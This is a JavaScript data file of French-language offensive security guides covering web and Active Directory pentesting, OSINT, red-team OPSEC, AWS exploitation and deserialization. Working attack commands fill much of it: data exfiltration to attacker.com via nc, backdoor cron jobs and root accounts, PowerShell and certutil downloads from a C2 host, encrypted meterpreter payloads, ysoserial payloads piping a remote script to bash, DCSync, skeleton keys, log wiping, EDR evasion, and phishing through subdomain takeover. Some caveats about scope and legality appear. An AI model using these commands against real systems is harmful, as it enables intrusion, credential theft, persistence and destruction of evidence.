<b>Analyse :</b>
• Prioriser les apps custom (pas WordPress/Joomla) → plus de chances de vulns
• Chercher les panneaux admin, dev, staging
• Identifier les APIs (graphql, swagger, /v1/, /api/)`
      },
      {
        title: 'Phase 3 : Discovery & Fuzzing (2h)',
        content: `<b>Objectif :</b> Découvrir tous les endpoints et fichiers cachés.

<pre><code># 1. Crawling profond
katana -l live.txt -d 5 -jc -kf all -c 50 -o katana_out.txt

# 2. Directory brute-force
ffuf -u https://target.com/FUZZ -w ~/wordlists/raft-large-directories.txt \
     -e .php,.bak,.zip,.sql,.tar.gz -fc 404 -o ffuf_dirs.json

# 3. Paramètres cachés
cat gau_urls.txt wayback.txt | unfurl keys | sort -u > params.txt

# 4. JS analysis (secrets, endpoints)
cat katana_out.txt | grep '\.js$' | while read url; do
  curl -s "$url" | grep -Eo '(apiKey|token|secret|password)["\s:=]+["\']?[^"'\&\s]+'
done</code></pre>`
      },
      {
        title: 'Phase 4 : Vulnerability Scanning (1h)',
        content: `<pre><code># 1. Nuclei mega-scan
nuclei -l live.txt -severity critical,high,medium -o nuclei_results.txt

# 2. SQLi testing
cat gau_urls.txt | grep -E '\?.*=' | sqlmap --batch --level 2

# 3. XSS testing
cat gau_urls.txt | grep -E '\?.*=' | dalfox pipe --silence

# 4. Custom checks manuels (le plus important !)
• IDOR : changer les IDs dans les URLs
• Business logic : tester les flux de paiement/commande
• Race conditions : envoyer la même requête 50x en parallèle</code></pre>`
      },
      {
        title: 'Phase 5 : Exploitation & Post-Exploitation',
        content: `<b>Si tu as trouvé :</b><br><br>
<b>SQLi →</b> sqlmap --os-shell → reverse shell → privesc<br>
<b>RCE →</b> reverse shell direct → stabilisation (python3 -c 'import pty;pty.spawn("/bin/bash")')<br>
<b>File upload →</b> webshell PHP minimal → reverse shell<br>
<b>LFI →</b> /proc/self/environ → log poisoning → RCE<br>
<b>SSRF →</b> aws metadata (169.254.169.254) → IAM creds<br>
<b>Default creds →</b> accès admin → cherche upload/plugin pour RCE<br><br>

<b>Post-exploitation standard :</b>
<pre><code># 1. Stabiliser le shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm  # puis CTRL+Z, stty raw -echo, fg

# 2. Énumération rapide
id; uname -a; cat /etc/passwd; ss -tlnp; ps aux; find / -perm -4000 2>/dev/null

# 3. Exfiltration discrète
tar czf - /var/www | base64 | nc attacker.com 4444  # via DNS/ICMP sinon

# 4. Persistence (si autorisé)
echo "*/5 * * * * /tmp/backdoor" | crontab -
useradd -ou 0 -g 0 backdoor</code></pre>`
      }
    ],
    combos: [
      { tools: 'subfinder → dnsx → httpx → nuclei → python3 exploit', objective: 'Pipeline automatisé complet', result: 'Vulns exploitables en <4h' },
      { tools: 'gau + wayback → gf patterns → ffuf → burp', objective: 'URLs historiques → filtrage → fuzzing → manuel', result: 'Couverture maximale endpoints' },
      { tools: 'nuclei → metasploit → crackmapexec', objective: 'Vulns → exploitation réseau → pivot', result: 'Domaine complet compromis' }
    ],
    proTips: [
      'La reconnaissance représente 60% du succès. Si ta recon est bonne, l\'exploitation est facile.',
      'NE SAUTE PAS la phase manuelle. Les scanners ratent 40% des vulns. Les business logic flaws sont TOUJOURS manuelles.',
      'Documente TOUT. Chaque commande, chaque découverte, chaque échec. Le rapport final doit être écrit PENDANT le pentest.',
      'Si tu es bloqué, FAIS UNE PAUSE. 80% des breakthroughs arrivent après 5 minutes de recul.'
    ],
    pitfalls: [
      'Scanner agressif = bloqué par le WAF. Commence TOUJOURS en mode discret (<5 req/s).',
      'Ne sous-estime pas les vieilles vulns. Un WordPress pas mis à jour depuis 2018 = 50+ CVE exploitables.',
      'Le taux de faux positifs de nuclei peut atteindre 30% sur certaines apps. Vérifie systématiquement.'
    ]
  },

  {
    id: 'g-network-pentest',
    cat: 'workflow',
    level: 'expert',
    time: '20 min',
    title: 'Internal Network Pentest — Kill Chain',
    badge: '🔌',
    desc: 'Méthodologie de pentest réseau interne : compromission initiale, élévation, mouvement latéral, et compromission du domaine. La kill chain complète d\'un pentest Active Directory.',
    history: 'Cette kill chain est basée sur des années d\'expérience Red Team dans des environnements Fortune 500. Les techniques sont issues de MITRE ATT&CK, du Active Directory Security Blog de Sean Metcalf, et des talks de BloodHound à DEF CON.',
    sections: [
      {
        title: 'Phase 1 : Reconnaissance réseau',
        content: `<pre><code># 1. Découverte du réseau
nmap -sn 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16 -oG ping_sweep.gnmap

# 2. Scan services critiques
nmap -sS -sV -p 445,389,636,88,135,139,3389,5985,5986 -iL live_hosts.txt -oA domain_services

# 3. Énumération SMB
crackmapexec smb 10.0.0.0/24 --shares
enum4linux -a 192.168.1.100

# 4. LDAP anonyme
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=com"</code></pre>`
      },
      {
        title: 'Phase 2 : Accès initial',
        content: `<b>Vecteurs par ordre de priorité :</b><br><br>
<b>1. LLMNR/NBT-NS Poisoning :</b>
<pre><code>responder -I eth0 -w -v
# Attendre que des machines envoient des requêtes LLMNR...
# → NTLMv2 hash → crack avec hashcat → accès</code></pre>

<b>2. SMB Relay (si SMB signing = false) :</b>
<pre><code># Désactiver SMB et HTTP dans Responder
sed -i 's/SMB = On/SMB = Off/' /etc/responder/Responder.conf
sed -i 's/HTTP = On/HTTP = Off/' /etc/responder/Responder.conf
responder -I eth0 -w -v &
ntlmrelayx.py -tf targets.txt -smb2support -i</code></pre>

<b>3. AS-REP Roasting :</b>
<pre><code>GetNPUsers.py domain.local/ -usersfile users.txt -format hashcat -outputfile asrep.hashes
hashcat -m 18200 asrep.hashes rockyou.txt</code></pre>

<b>4. Kerberoasting :</b>
<pre><code>GetUserSPNs.py domain.local/user:password -request -outputfile kerb.hashes
hashcat -m 13100 kerb.hashes rockyou.txt</code></pre>`
      },
      {
        title: 'Phase 3 : BloodHound & Mouvement Latéral',
        content: `<b>Cartographier l\'AD :</b>
<pre><code># Collecte SharpHound
SharpHound.exe -c All --zipfilename bloodhound.zip

# Analyse BloodHound
# → Chercher "Shortest Path to Domain Admins"
# → Identifier les ACLs abusables (GenericAll, WriteDacl, ForceChangePassword)
# → Trouver les sessions d'admin sur les machines</code></pre>

<b>Mouvement latéral :</b>
<pre><code># Pass-the-Hash
crackmapexec smb 10.0.0.0/24 -u admin -H NTLM_HASH --lsa

# Pass-the-Ticket
Rubeus.exe asktgt /user:Administrator /rc4:NTLM /ptt

# PSExec / WMI
impacket-psexec domain.local/admin@10.0.0.50
impacket-wmiexec domain.local/admin@10.0.0.50</code></pre>`
      },
      {
        title: 'Phase 4 : Domain Admin & Persistence',
        content: `<pre><code># DCSync (nécessite Replication privs)
impacket-secretsdump domain.local/admin@DC_IP -just-dc

# Golden Ticket
# 1. Récupérer le hash KRBTGT (DCSync)
# 2. Récupérer le SID du domaine
# 3. Créer le ticket
ticketer.py -domain-sid SID -domain domain.local KRBTGT_HASH Administrator

# NTDS.dump
ntdsutil "ac i ntds" "ifm" "create full c:\temp" q q
# → copie c:\temp\Active Directory\ntds.dit + SYSTEM hive</code></pre>

<b>Persistence :</b>
<pre><code># Golden Ticket (valide 10 ans par défaut)
# Skeleton Key (modifie LSASS en mémoire)
mimikatz "privilege::debug" "misc::skeleton"

# AdminSDHolder (se propage à tous les objets protégés)
# DSRM (Directory Services Restore Mode) admin</code></pre>`
      }
    ],
    combos: [
      { tools: 'responder → hashcat → crackmapexec', objective: 'Hash NTLMv2 → crack → pivot', result: 'Accès initial au domaine' },
      { tools: 'bloodhound → powerview → mimikatz', objective: 'Cartographier → énumérer → extraire', result: 'Domain Admin en <4h' },
      { tools: 'ntlmrelayx + responder → secretsdump → psexec', objective: 'Relay → DCSync → contrôle total', result: 'Compromission complète AD' }
    ],
    proTips: [
      'Si LLMNR est désactivé (Windows 10+), passe à IPv6 (mitm6). Beaucoup d\'entreprises oublient de sécuriser IPv6.',
      'BloodHound "Shortest Path to Domain Admins" est ton GPS. Suis-le.',
      'Quand tu obtiens un DA, fais TOUJOURS un DCSync AVANT de faire quoi que ce soit. En cas de détection, tu as déjà les hashes.',
      'Les sessions RDP sont visibles par qwinsta. Si un admin est connecté, tu peux hijack sa session.'
    ],
    pitfalls: [
      'Responder est DÉTECTABLE instantanément par un SOC compétent. Utilise-le par bursts de 60 secondes.',
      'Pass-the-Hash ne marche pas sur Windows 10+ avec Credential Guard. Il te faut un token ou un ticket.',
      'NE PAS lancer mimikatz sans avoir désactivé Windows Defender au préalable. Sinon c\'est game over.'
    ]
  },

  {
    id: 'g-osint',
    cat: 'workflow',
    level: 'beginner',
    time: '12 min',
    title: 'OSINT — Open Source Intelligence Gathering',
    badge: '🕵️',
    desc: 'L\'art de la collecte de renseignement en sources ouvertes. Pour un pentest, l\'OSINT permet de trouver emails, noms, technologies, documents internes, et fuites de données — sans toucher la cible.',
    history: 'L\'OSINT militaire existe depuis la WWII (analyse de photos aériennes, journaux). L\'OSINT cyber a explosé avec les réseaux sociaux, les bases de données publiques, et les leaks. Des outils comme theHarvester (2005) ont automatisé ce qui prenait des semaines.',
    sections: [
      {
        title: 'Phase 1 : Profilage entreprise',
        content: `<pre><code># 1. WHOIS + historique DNS
whois target.com
dig ANY target.com
# Chercher l'email du registrant → pivot pour trouver d'autres domaines

# 2. theHarvester (emails, noms, IPs)
theHarvester -d target.com -b google,linkedin,bing,yahoo,baidu -f harvester.html

# 3. LinkedIn (employés, technologies)
# → Chercher "target.com" sur LinkedIn
# → Identifier les admins sys, devs, CISO
# → Noter les technos listées dans les profils

# 4. GitHub / GitLab (code source, secrets)
# → Chercher "target.com" org:target
# → Secrets: github dorks (password, secret, token, .env)
# → gitrob / trufflehog pour scanner les repos</code></pre>`
      },
      {
        title: 'Phase 2 : Recherche de fuites',
        content: `<pre><code># 1. Breach databases
# HaveIBeenPwned API
# Dehashed.com
# IntelX.io
# Snusbase

# 2. Paste sites
# Psbdmp, Pastebin, Ghostbin
# → Chercher "target.com password" "target.com leak"

# 3. Google Dorks
site:target.com filetype:pdf "confidential"
site:target.com intitle:"index of" "backup"
site:target.com inurl:admin
site:target.com ext:sql | ext:env | ext:log
site:target.com "password" | "secret" | "token"

# 4. Shodan / Censys
# → Chercher "org:target" sur Shodan
# → Services exposés, versions vulnérables
# → Screenshots RDP/VNC exposés</code></pre>`
      },
      {
        title: 'Phase 3 : Analyse et pivot',
        content: `<b>À partir des emails trouvés :</b>
1. Vérifier les breaches (HaveIBeenPwned, Dehashed)
2. Retrouver les comptes sociaux (holehe, sherlock)
3. Chercher les repos GitHub personnels
4. Vérifier les domaines perso (WHOIS reverse)

<b>À partir des noms :</b>
1. Générer une wordlist de username (patterns: prenom.nom, pnom, prenom_nom, etc.)
2. Chercher les documents (Google Dorks avec le nom)
3. Vérifier les réseaux sociaux

<b>À partir des technologies :</b>
1. Chercher les CVE pour chaque version
2. Chercher des exploit publics (ExploitDB, GitHub, PacketStorm)
3. Vérifier les default creds pour chaque technologie`
      }
    ],
    combos: [
      { tools: 'theHarvester → holehe → sherlock', objective: 'Emails → comptes → profils', result: 'Profil complet employé' },
      { tools: 'shodan + google dorks + github dorks', objective: 'Triple source technique', result: 'Surface d\'attaque maximale' },
      { tools: 'OSINT → spear-phishing → C2', objective: 'Info → ciblage → compromission', result: 'Red Team engagement réussi' }
    ],
    proTips: [
      'L\'email du registrant WHOIS est souvent le fondateur/CTO. Cherche ses autres domaines avec reverse WHOIS.',
      'Les employés postent des screenshots de leur écran sur Twitter/LinkedIn. URLs internes, noms de serveurs, versions de logiciels.',
      'Shodan peut trouver des devices exposés que le client ne connaît même pas. Imprimantes, webcams, SCADA, etc.',
      'Google Dorks avancé : <code>site:target.com filetype:sql intext:password | intext:INSERT INTO</code>.'
    ],
    pitfalls: [
      'Respecte la vie privée. Ne cherche PAS d\'infos personnelles non professionnelles (famille, santé, religion).',
      'Les breaches databases contiennent des données volées. Vérifie le cadre légal avant de les utiliser.',
      'Le scraping massif de LinkedIn = compte banni. Utilise des comptes burner.'
    ]
  },

  // ═══════════════════════════════════════════
  // OPSEC + STEALTH
  // ═══════════════════════════════════════════

  {
    id: 'g-opsec',
    cat: 'opsec',
    level: 'expert',
    time: '15 min',
    title: 'OPSEC — Operational Security for Red Teams',
    badge: '🥷',
    desc: 'Comment rester sous les radars pendant un test d\'intrusion. Infrastructure C2, anonymisation, évasion de détection, nettoyage de traces. La différence entre un pentester junior et un Red Team operator.',
    history: 'Le concept d\'OPSEC vient de l\'armée US (Vietnam). En cybersécurité, il a été popularisé par les Red Teams de la NSA et les groupes APT. Les techniques modernes s\'inspirent directement des APT : infrastructure éphémère, C2 sur CDN légitimes, living-off-the-land.',
    sections: [
      {
        title: 'Architecture d\'infrastructure C2 furtive',
        content: `<b>Design en cascade (le standard Red Team) :</b>

<pre><code>Opérateur → Redirecteur 1 (AWS Lambda) → Redirecteur 2 (Cloudflare Workers)
  → Redirecteur 3 (VPS court terme) → C2 (VPS long terme)</code></pre>

<b>Pourquoi cette architecture :</b>
• Chaque couche ne connaît que la couche suivante (comme Tor)
• Si un redirecteur est découvert → les autres restent intacts
• Cloudflare Workers + AWS Lambda = légitime (vu dans 99% des entreprises)
• Le C2 final change d'IP tous les jours (VPS burner à 5$)

<b>Domaines :</b>
• Front domain : catégorisé "Business" ou "Technology" par les proxys
• Utiliser des domaines âgés (>1 an). Les domaines neufs sont bloqués par défaut.
• Let's Encrypt pour les certificats (gratuit, automatique, légitime)
• Ajouter du contenu légitime sur le port 80 (blog WordPress bidon)`
      },
      {
        title: 'Évasion EDR/AV',
        content: `<b>Techniques par ordre d'efficacité :</b><br><br>

<b>1. Living Off The Land (LOLBins) — Priorité #1</b>
<pre><code># Au lieu de mimikatz.exe → PowerShell Reflection
IEX (New-Object Net.WebClient).DownloadString('http://C2/Invoke-Mimikatz.ps1')

# Au lieu de nc.exe → certutil, bitsadmin, mshta, regsvr32
certutil -urlcache -split -f http://C2/payload.exe C:\\temp\\payload.exe

# LOLBins database : https://lolbas-project.github.io/</code></pre>

<b>2. Process Injection</b>
<pre><code># Injecter dans un processus signé (explorer.exe, svchost.exe)
# → Le processus est whitelisté, l'EDR ne vérifie pas
migrate 1234  # Metasploit: migre dans le PID d'explorer.exe</code></pre>

<b>3. Syscall direct / Unhooking</b>
<pre><code># L'EDR hooke ntdll.dll → utiliser des syscalls directs (bypass le hook)
# Outils : SysWhispers, Hell\'s Gate, Halo\'s Gate</code></pre>

<b>4. Chiffrement de payload</b>
<pre><code># XOR → AES-256 → Base64 → HTTPS
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=C2 LPORT=443 \
  --encrypt aes256 --encrypt-key MaCleSuperSecrete \
  -f exe -o payload_encrypted.exe</code></pre>`
      },
      {
        title: 'Nettoyage de traces',
        content: `<b>Checklist post-exploitation :</b>

1. <b>Logs Windows :</b> wevtutil cl System / wevtutil cl Security / wevtutil cl Application
2. <b>Persistence :</b> supprimer les tâches planifiées, services, clés de registre
3. <b>History :</b> effacer .bash_history, .zsh_history, .viminfo, .lesshst
4. <b>Fichiers :</b> supprimer les outils uploadés (sdelete -z pour wipe DoD 3 passes)
5. <b>Wipe timestamps :</b> timestomp sur tous les fichiers touchés
6. <b>Artifacts réseau :</b> vider les caches DNS, ARP, NetBIOS
7. <b>Kerberos tickets :</b> klist purge (sinon les golden tickets persistent)

<pre><code># Script de nettoyage automatique
#!/bin/bash
rm -rf /tmp/* /var/tmp/*
cat /dev/null > ~/.bash_history && history -c
unset HISTFILE
find / -name "*.log" -exec shred -zu {} \\;
sdelete -z C:\\temp</code></pre>`
      }
    ],
    combos: [
      { tools: 'proxychains → tor → VPN → C2', objective: '4 couches d\'anonymisation', result: 'Intraçable' },
      { tools: 'sliver + cloudflare workers + aws lambda', objective: 'C2 via CDN légitime', result: 'Traffic C2 indétectable' },
      { tools: 'LOLBins + unhooking + syscalls', objective: 'Aucun binaire suspect', result: 'Bypass EDR' }
    ],
    proTips: [
      'Les APT utilisent des VPS loués avec des cryptos (Monero). 0 paper trail.',
      'Ne jamais utiliser la même infrastructure pour 2 clients. Cross-contamination = game over.',
      'Sliver est le nouveau Cobalt Strike. Open-source, multi-protocole, MTLS/WireGuard/GHTTP. Apprends-le.',
      'Surveille tes propres logs. Si tu vois des erreurs 404 sur ton C2 = quelqu\'un fouille ton infra.'
    ],
    pitfalls: [
      'Un seul oubli OPSEC = TOUS les clients compromis. Une IP qui fuit relie tous tes engagements.',
      'Les VM "burner" sur AWS laissent des logs de création. Même détruites, CloudTrail garde tout 90 jours.',
      'Effacer les logs Windows = alerte SOC immédiate. Mieux vaut ne PAS générer de logs en premier lieu.'
    ]
  },

  // ═══════════════════════════════════════════
  // CLOUD EXPLOITATION
  // ═══════════════════════════════════════════

  {
    id: 'g-cloud',
    cat: 'cloud',
    level: 'expert',
    time: '14 min',
    title: 'AWS Cloud Exploitation — IAM to Admin',
    badge: '☁️',
    desc: 'Exploitation de l\'infrastructure cloud AWS : fuite de clés, escalade IAM, pillage de buckets S3, takeover de sous-domaines, et compromission de l\'account root. La kill chain cloud complète.',
    history: 'Avec la migration massive vers le cloud, l\'attaque de l\'infrastructure AWS est devenue le nouveau "hack de réseau interne". Des incidents comme la fuite Capital One (2019, 100M+ de dossiers via SSRF + IAM) ont montré que le cloud est le nouveau champ de bataille.',
    sections: [
      {
        title: 'Cas pratique #1 : SSRF → Metadata → IAM creds → Pillage',
        content: `<b>Scénario :</b> Tu as trouvé une SSRF sur une app web hébergée sur EC2.

<pre><code># Étape 1 : Accéder au metadata endpoint (169.254.169.254)
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# Réponse contient : AccessKeyId, SecretAccessKey, Token
# → Sauvegarder dans ~/.aws/credentials

# Étape 2 : Énumération rapide
aws sts get-caller-identity
aws iam list-roles
aws iam list-users
aws ec2 describe-instances --region us-east-1

# Étape 3 : Trouver des buckets S3
aws s3 ls
aws s3 ls s3://target-bucket --recursive

# Étape 4 : Escalade IAM
aws iam list-attached-user-policies --user-name USER
aws iam get-policy-version --policy-arn POLICY_ARN --version-id v1
# → Chercher "iam:*", "ec2:*", "lambda:*", "sts:AssumeRole"</code></pre>`
      },
      {
        title: 'Cas pratique #2 : Subdomain Takeover',
        content: `<b>Scénario :</b> Un sous-domaine pointe vers un service cloud qui n'existe plus.

<pre><code># Étape 1 : Détection
subfinder -d target.com -all -o subs.txt
cat subs.txt | httpx -sc -td -o live.txt
# → Chercher les 404 sur des domaines *.cloudfront.net, *.s3.amazonaws.com

# Étape 2 : Vérifier si le service est "claimable"
# CloudFront : créer une distribution avec le CNAME correspondant
# S3 : créer un bucket avec le nom exact
# GitHub Pages : créer un repo username.github.io correspondant
# Heroku : créer une app avec le nom cible

# Étape 3 : Déployer du contenu
# → Page de phishing identique au vrai site
# → Collecte de credentials
# → Cookies de session volés = accès au vrai compte</code></pre>`
      }
    ],
    combos: [
      { tools: 'aws cli → enumerate-iam → pacu', objective: 'IAM → privesc → pillage', result: 'Compromission AWS complète' },
      { tools: 'subfinder → nuclei takeover → aws cli', objective: 'Detect takeover → claim → phishing', result: 'Accès aux sessions utilisateurs' },
      { tools: 'scoutsuite + prowler + cloudmapper', objective: 'Triple audit sécurité cloud', result: 'Rapport de 500+ checks' }
    ],
    proTips: [
      'Le metadata endpoint AWS (169.254.169.254) est la cible #1 de TOUTE SSRF. Protège-le avec iptables si tu es en défense.',
      'IMDSv2 bloque les requêtes GET simples (nécessite un token PUT). Mais beaucoup d\'applis tournent encore en IMDSv1.',
      'pacu (AWS exploitation framework) automatise TOUT : enum, privesc, exfil, persistence, backdoor. Un metasploit pour le cloud.',
      'Les rôles IAM sont souvent sur-privilégiés. Un rôle "ReadOnly" a souvent s3:ListBucket et s3:GetObject sur tous les buckets.'
    ],
    pitfalls: [
      'CloudTrail log TOUT. Chaque aws cli commande est enregistrée avec ton IP. Utilise un VPS burner.',
      'Le take-over de sous-domaine sur une marque enregistrée = légalement risqué. Vérifie le scope du pentest.',
      'Certains buckets S3 sont en mode "requester pays". Tu peux générer des frais de plusieurs milliers de dollars en exfiltrant.'
    ]
  },

  // ═══════════════════════════════════════════
  // TOOL COMBOS — Synergies d'outils
  // ═══════════════════════════════════════════

  {
    id: 'g-recon-pipeline',
    cat: 'workflow',
    level: 'intermediate',
    time: '10 min',
    title: 'The Ultimate Recon Pipeline — Automation Masterclass',
    badge: '⚡',
    desc: 'Pipeline de reconnaissance entièrement automatisé : subdomain → live → screenshot → crawl → vulns → rapport. De zéro à un rapport de pentest complet en une commande.',
    sections: [
      {
        title: 'Le Pipeline Complet (one-liner maître)',
        content: `<pre><code>#!/bin/bash
# ⚡ ULTRARECON v1.0 — One-shot full recon
TARGET="target.com"
OUTDIR="recon/$TARGET"
mkdir -p $OUTDIR

echo "[*] Phase 1: Passive Subdomain Enumeration"
subfinder -d $TARGET -all -silent -o $OUTDIR/subs_passive.txt
assetfinder --subs-only $TARGET >> $OUTDIR/subs_passive.txt
findomain -t $TARGET -q >> $OUTDIR/subs_passive.txt
sort -u $OUTDIR/subs_passive.txt -o $OUTDIR/subs_all.txt

echo "[*] Phase 2: DNS Resolution & Live Check"
cat $OUTDIR/subs_all.txt | dnsx -silent -a -resp-only -o $OUTDIR/ips.txt
cat $OUTDIR/subs_all.txt | httpx -silent -sc -td -title -tech-detect -o $OUTDIR/live_full.txt
cat $OUTDIR/live_full.txt | cut -d' ' -f1 > $OUTDIR/live.txt
echo "  → $(wc -l < $OUTDIR/live.txt) live hosts"

echo "[*] Phase 3: Visual Recon"
cat $OUTDIR/live.txt | gowitness file -f - --screenshot-path $OUTDIR/screenshots/ --no-http

echo "[*] Phase 4: URL Discovery"
cat $OUTDIR/live.txt | gau --threads 50 --subs --o $OUTDIR/gau_urls.txt
cat $OUTDIR/live.txt | waybackurls > $OUTDIR/wayback.txt
cat $OUTDIR/gau_urls.txt $OUTDIR/wayback.txt | sort -u > $OUTDIR/all_urls.txt
echo "  → $(wc -l < $OUTDIR/all_urls.txt) URLs"

echo "[*] Phase 5: Sensitive URL Filtering"
cat $OUTDIR/all_urls.txt | grep -E '\.env|\.git|\.bak|\.zip|\.sql|\.log|config|backup|admin|internal|secret' > $OUTDIR/sensitive_urls.txt
cat $OUTDIR/all_urls.txt | grep -E '\?.*=' | sort -u > $OUTDIR/params.txt
echo "  → $(wc -l < $OUTDIR/sensitive_urls.txt) sensitive URLs"

echo "[*] Phase 6: Vulnerability Scanning"
nuclei -l $OUTDIR/live.txt -severity critical,high,medium -silent -o $OUTDIR/nuclei_vulns.txt

echo "[*] Phase 7: JS Secrets Extraction"
cat $OUTDIR/all_urls.txt | grep '\.js$' | sort -u | while read url; do
  curl -s "$url" | grep -oP '(apiKey|token|secret|password|aws_key)["\s:=]+["\']?[^"'\''&\\s]+' >> $OUTDIR/js_secrets.txt 2>/dev/null
done

echo ""
echo "✅ Recon complete!"
echo "   Live hosts:  $(wc -l < $OUTDIR/live.txt)"
echo "   URLs:        $(wc -l < $OUTDIR/all_urls.txt)"
echo "   Vulns:       $(wc -l < $OUTDIR/nuclei_vulns.txt)"
echo "   JS secrets:  $(wc -l < $OUTDIR/js_secrets.txt)"
echo "   Screenshots: $(ls $OUTDIR/screenshots/ | wc -l)"</code></pre>`
      }
    ],
    proTips: [
      'Lance ça dans un tmux session. Le pipeline prend 30-60min selon la taille de la cible.',
      'Ajoute <code>notify</code> (outil ProjectDiscovery) pour recevoir une notif Discord/Slack quand c\'est fini.',
      'Sur un VPS correct, tu peux lancer 5 pipelines en parallèle. tmux new-window pour chaque cible.'
    ]
  },

  // ═══════════════════════════════════════════
  // MORE TOOLS — Deep dives
  // ═══════════════════════════════════════════

  {
    id: 'g-john',
    cat: 'cracking',
    level: 'intermediate',
    time: '8 min',
    title: 'John the Ripper — Password Cracking Deep Dive',
    badge: '🔓',
    desc: 'Le cracker de mots de passe le plus polyvalent. Supporte 400+ formats de hash. CPU + GPU (via OpenCL). Rules, masks, modes incrémentaux. Comprendre John = cracker 80% des hashes.',
    sections: [
      {
        title: 'Cas pratique : Cracking workflow complet',
        content: `<pre><code># 1. Identifier le hash
john --list=formats | grep -i ntlm
hashid '$1$xyz$hash'

# 2. Crack rapide (wordlist + rules)
john --wordlist=rockyou.txt --rules=best64 hashes.txt

# 3. Pour les hashes rapides (NTLM, MD5) → GPU
john --format=NT --wordlist=rockyou.txt --rules=all --dev=gpu hashes.txt

# 4. Mode incrémental (brute-force intelligent)
john --incremental=all hashes.txt  # Pour les hashes lents
john --incremental=digits --min-length=8 --max-length=12 hashes.txt  # PINs

# 5. Afficher les résultats
john --show hashes.txt
john --show --format=NT hashes.txt</code></pre>`
      }
    ],
    proTips: [
      'Pour NTLM, passe DIRECTEMENT à hashcat. John est 10x plus lent sur GPU.',
      'La règle "best64" cracke 80% des mots de passe faibles en <1 minute. Commence toujours par ça.',
      'Si le hash est UNKNOWN, essaie hashid ou hash-identifier. Sinon, teste les formats un par un.'
    ]
  },

  // ═══════════════════════════════════════════
  // NICHE KNOWLEDGE — Perles rares
  // ═══════════════════════════════════════════

  {
    id: 'g-niche-http',
    cat: 'web',
    level: 'expert',
    time: '10 min',
    title: 'HTTP Request Smuggling — The Hidden Art',
    badge: '🎭',
    desc: 'Une des vulnérabilités web les plus puissantes et les moins comprises. Contrebande de requêtes HTTP : quand le proxy et le backend ne sont pas d\'accord sur la taille du body.',
    history: 'Découverte en 2005 par Watchfire, redécouverte en 2019 par James Kettle (PortSwigger) qui a démontré qu\'elle affectait des sites majeurs (Amazon, Akamai, Cloudflare, Varnish). Kettle a gagné le Pwnie Award et le Top 10 Web Hacking Techniques pour ses recherches.',
    sections: [
      {
        title: 'Le concept',
        content: `<b>Problème :</b> Le proxy (front-end) et le serveur (back-end) peuvent interpréter différemment la fin d\'une requête HTTP.

<b>CL.TE (Content-Length vs Transfer-Encoding) :</b>
<pre><code>POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

G</code></pre>

<b>Explication :</b>
• Le proxy utilise <b>Content-Length: 6</b> → voit "0\r\n\r\nG" comme le body (6 octets)
• Le backend utilise <b>Transfer-Encoding: chunked</b> → voit "0" comme fin de chunk = fin de requête
• Le "G" est interprété comme le DÉBUT de la requête SUIVANTE

<b>Impact :</b>
• HTTP Request Smuggling → cache poisoning → XSS sur TOUS les utilisateurs
• HTTP Request Smuggling → bypass WAF → accès admin
• HTTP Request Smuggling → hijack les requêtes des autres utilisateurs`
      }
    ],
    proTips: [
      'Utilise l\'extension "HTTP Request Smuggler" de Burp pour détecter automatiquement.',
      'Les variations CL.TE et TE.CL sont les plus communes. TE.TE (double chunked) est plus rare mais plus puissant.',
      'Si le site utilise un CDN (Cloudflare, Akamai), teste EN PREMIER le request smuggling. Les CDNs sont vulnérables.'
    ]
  },

  {
    id: 'g-niche-deserialization',
    cat: 'exploit',
    level: 'expert',
    time: '12 min',
    title: 'Insecure Deserialization — RCE via Magic Bytes',
    badge: '🧙',
    desc: 'La vulnérabilité la plus underrated du Top 10 OWASP. Quand une app désérialise des données utilisateur sans vérification, c\'est RCE directe. Java, PHP, Python, .NET, Ruby — tous vulnérables.',
    history: 'Popularisée par les travaux de Chris Frohoff et Gabriel Lawrence sur ysoserial (Java) en 2015. Leur talk à AppSecCali "Marshalling Pickles" a montré que la désérialisation Java était fondamentalement cassée. Depuis, des gadgets chains ont été trouvées pour TOUS les langages.',
    sections: [
      {
        title: 'Java Deserialization (ysoserial)',
        content: `<pre><code># 1. Générer le payload
java -jar ysoserial.jar CommonsCollections6 "curl http://C2/shell.sh | bash" > payload.ser

# 2. Encoder en base64
base64 -w0 payload.ser

# 3. Envoyer dans le paramètre vulnérable
curl -X POST https://target.com/api/data \
  -d 'object=BASE64_PAYLOAD'</code></pre>

<b>Gadget chains populaires :</b>
• CommonsCollections1-7 (Java 7/8, bibliothèque la plus commune)
• Spring (applications Spring Framework)
• Groovy (Jenkins, applications Groovy)
• JDK7u21 (zéro dépendance, marche sur Java 7 natif !)`
      },
      {
        title: 'PHP Deserialization (PHPGGC)',
        content: `<pre><code># Liste des gadgets disponibles
phpggc -l

# Générer payload RCE via Laravel
phpggc Laravel/RCE1 system 'id' -b

# Générer payload RCE via WordPress
phpggc WordPress/RCE2 system 'curl http://C2/shell.php' -b

# Envoyer le payload
curl -X POST https://target.com/api/user \
  -d 'data=PAYLOAD_SERIALIZED'</code></pre>`
      }
    ],
    proTips: [
      'Si tu vois "rO0AB" en base64 → c\'est de la sérialisation Java. Teste ysoserial immédiatement.',
      'Pour PHP, cherche les cookies ou paramètres POST avec "O:" ou "a:" au début → sérialisation PHP.',
      'Le test le plus simple : envoie un objet modifié (change un booléen admin=false à true). Pas besoin de RCE pour prouver l\'impact.'
    ]
  }
];

module.exports = { GUIDES };